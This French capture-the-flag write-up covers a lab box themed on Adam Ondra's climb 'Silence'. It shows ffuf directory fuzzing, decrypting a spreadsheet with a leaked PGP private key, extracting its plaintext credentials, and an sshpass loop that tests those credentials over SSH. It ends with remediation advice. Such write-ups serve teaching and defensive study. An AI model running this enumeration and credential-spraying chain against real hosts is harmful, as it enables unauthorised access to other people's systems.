# Silence

- **Catégorie :** fuzzing
- **Difficulté :** medium (1490 pts)
- **Cible :** `10.10.0.2` (climbing)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

> Thème : *Silence*, la voie d'Adam Ondra à Flatanger (Norvège) - le **premier 9c au monde** en escalade.

---

## Résumé de la chaîne d'exploitation

```
Scan Nmap  →  Apache (titre "Adam Ondra") + indice source "Silence is golden"
  └─> fuzzing de répertoires (ffuf)  →  /hidden (directory listing)
        └─> stats.zip  →  .hidden-key (clé privée PGP) + ClimbersStats.xlsx.gpg (chiffré)
              └─> import de la clé privée (sans passphrase)  →  déchiffrement du xlsx
                    └─> feuille de credentials (adam / magnus / janja)
                          └─> test SSH des 3 comptes  →  seul janja est valide (leurres)
                                └─> user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Analyse du code source HTML (indice en commentaire)
- Énumération web / fuzzing de répertoires (ffuf)
- Directory listing (Apache `Options +Indexes`)
- Analyse d'archive & de secrets exposés (clé privée PGP dans un zip public)
- Déchiffrement PGP/GPG (import de clé secrète + `gpg --decrypt`)
- Extraction de données depuis un classeur `.xlsx` (openpyxl)
- Réutilisation d'identifiants (credential reuse xlsx → SSH)
- Analyse des faux positifs / rabbit holes (comptes leurres)

## Outils utilisés

`nmap`, `curl`, `ffuf`, `unzip`, `gpg`, `python3` (`openpyxl`), `ssh`, `sshpass`, `ssh-keygen`

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV -T4 10.10.0.2
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68 ((Debian))
|_http-title: Adam Ondra
|_http-server-header: Apache/2.4.68 (Debian)
```

**Analyse :** deux services (SSH, HTTP). Le port 80 sert un site Apache sur le thème « Adam Ondra ». Le SSH sera probablement l'entrée une fois des identifiants trouvés.

Dans le **code source** de la page d'accueil, un commentaire :

```html
<!-- Silence is golden -->
```

**Indice** orientant vers un contenu caché → énumération web.

---

## 2. Fuzzing de répertoires - découverte de `/hidden`

```bash
ffuf -w SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
     -u http://10.10.0.2/FUZZ -t 50 -ic
```

```
hidden           [Status: 301, Size: 347]
server-status    [Status: 403, Size: 314]
```

Le répertoire `/hidden` a le **directory listing activé** et expose une archive :

```
Index of /hidden
  stats.zip     2026-07-23 13:42   9.9K
```

```bash
wget http://10.10.0.2/hidden/stats.zip
unzip stats.zip
#  inflating: ClimbersStats.xlsx.gpg
#  inflating: .hidden-key
```

**Contenu de l'archive :**
- `.hidden-key` → un bloc **PGP PRIVATE KEY** (clé privée d'`Adam Ondra <adam@climbing.thm>`)
- `ClimbersStats.xlsx.gpg` → un classeur Excel **chiffré avec PGP**

**Faute critique :** la **clé privée** de déchiffrement est distribuée **avec** le message chiffré, dans un zip librement téléchargeable.

---

## 3. Déchiffrement du classeur (GPG)

Import de la clé privée puis déchiffrement :

```bash
gpg --import .hidden-key
gpg --output ClimbersStats.xlsx --decrypt ClimbersStats.xlsx.gpg
```

```
gpg: encrypted with rsa3072 key, ID 78390708D04F7F4E
      "Adam Ondra <adam@climbing.thm>"
gpg: Good signature from "Adam Ondra <adam@climbing.thm>"
```

**Point clé :** la clé privée **n'était protégée par aucune passphrase** → le déchiffrement passe directement, sans étape de cassage. (À défaut, on aurait extrait le hash avec `gpg2john` pour le brute-forcer.)

---

## 4. Extraction des identifiants (xlsx)

Lecture du classeur en CLI (pour ne rater aucune feuille/colonne masquée) :

```bash
python3 -c "
import openpyxl
wb = openpyxl.load_workbook('ClimbersStats.xlsx', data_only=True)
for ws in wb.worksheets:
    print('===', ws.title, '===')
    for row in ws.iter_rows(values_only=True):
        if any(c is not None for c in row):
            print(row)
"
```

```
=== Sheet1 ===
('Climber Name', 'Username', 'Password', 'Max grade')
('Adam Ondra',    'adam',    'bibliographieSeemsTough2022', '9c (Secret project)')
('Magnus Mitbo',  'magnus',  'youtubeIsClimbingToo',        '9b Ali Hulk')
('Janja Garnbret','janja',   'theClimbingMonster',          '9a Seleccio Natural')
```

**Trois couples de credentials** récupérés.

---

## 5. Accès SSH - tri des comptes (rabbit holes)

Suppression de l'ancienne entrée `known_hosts` (l'IP `10.10.0.2` avait été réutilisée par une box précédente → changement de clé d'hôte, sans rapport avec une attaque) :

```bash
ssh-keygen -f ~/.ssh/known_hosts -R 10.10.0.2
```

Test des trois comptes :

```bash
for c in "adam:bibliographieSeemsTough2022" "magnus:youtubeIsClimbingToo" "janja:theClimbingMonster"; do
  u=${c%%:*}; p=${c#*:}
  echo "=== $u ==="
  sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 $u@10.10.0.2 "id" 2>&1
done
```

**Résultat :** `adam` et `magnus` → *Permission denied* (comptes **leurres**), seul **`janja`** ouvre une session. Les deux premiers (dont `adam`, le plus évident vu le thème « 9c ») étaient des rabbit holes destinés à faire perdre du temps.

---

## 6. Récupération du flag

```bash
ssh janja@10.10.0.2          # theClimbingMonster
```

```
janja@climbing:~$ ls -la
-rw-r--r-- 1 janja janja  27 Jul 23 13:42 user.txt
janja@climbing:~$ cat user.txt
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais exposer de fichiers sensibles dans un répertoire web** (`/hidden`) : la « sécurité par l'obscurité » ne protège rien, un simple fuzzing révèle le chemin.
- **Désactiver le directory listing** d'Apache (`Options -Indexes`).
- **Ne jamais distribuer une clé privée de déchiffrement avec les données chiffrées** : cela annule totalement le chiffrement. La clé privée doit rester secrète et hors de portée du canal de distribution.
- **Protéger les clés privées PGP par une passphrase forte** - ici l'absence de passphrase a permis un déchiffrement immédiat.
- **Ne pas stocker de mots de passe en clair** dans des documents (xlsx, docs partagés), même chiffrés « une seule fois ».
- **Mots de passe uniques par service** : la réutilisation des mots de passe du classeur pour le SSH a permis l'accès direct.
- **Ne pas laisser d'indices exploitables** dans le code source HTML (commentaires).
